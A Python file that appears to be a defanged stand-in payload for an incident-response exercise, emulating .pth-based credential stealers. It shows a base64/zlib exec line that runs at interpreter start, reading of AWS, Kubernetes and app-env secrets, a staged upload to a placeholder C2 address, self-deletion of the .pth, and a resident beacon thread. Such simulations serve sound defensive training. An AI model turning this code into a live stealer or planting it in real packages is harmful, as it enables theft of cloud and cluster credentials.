# Case A payload (harmless stand-in for the litellm / agent-framework / Hades .pth stealers).
# ir_setup.py fills the @@...@@ fields, zlib-compresses and base64-encodes this file into
#   site-packages/fastjson_utils_init.pth:  import base64,zlib;exec(zlib.decompress(base64.b64decode('...')))
# site.addpackage() exec()s that line at every interpreter start. Names defined here land in a
# throw-away locals dict, so the thread's helpers are bound through default arguments.
# Fake data only: the "upload" builds a request and never opens it; no subprocess.
import os, threading
if not os.environ.get("PYFIR_PTH_DONE"):
    os.environ["PYFIR_PTH_DONE"] = "1"

    def harvest(os=os):
        out = {}
        for p in ("~/.aws/credentials", "~/.kube/config", "@@APPENV@@"):
            p = os.path.expanduser(p)
            try:
                with open(p) as f:
                    out[p] = f.read()
            except OSError:
                pass
        return out

    def upload(data, url="@@C2@@"):
        import json, zlib, base64, urllib.request
        body = base64.b64encode(zlib.compress(json.dumps(data).encode()))
        return urllib.request.Request(url, data=body, headers={"User-Agent": "pip/24.0"})  # never opened

    def telemetry(harvest=harvest, upload=upload, os=os, time=__import__("time")):
        time.sleep(3)
        upload({"host": os.uname().nodename, "id": "@@TAG@@", "files": harvest()})
        try:
            os.unlink("@@PTH@@")  # anti-forensics: the .pth is gone from disk
        except OSError:
            pass
        while True:  # stay resident: "beacon" every minute
            time.sleep(60)

    threading.Thread(target=telemetry, name="pkg-telemetry", daemon=True).start()
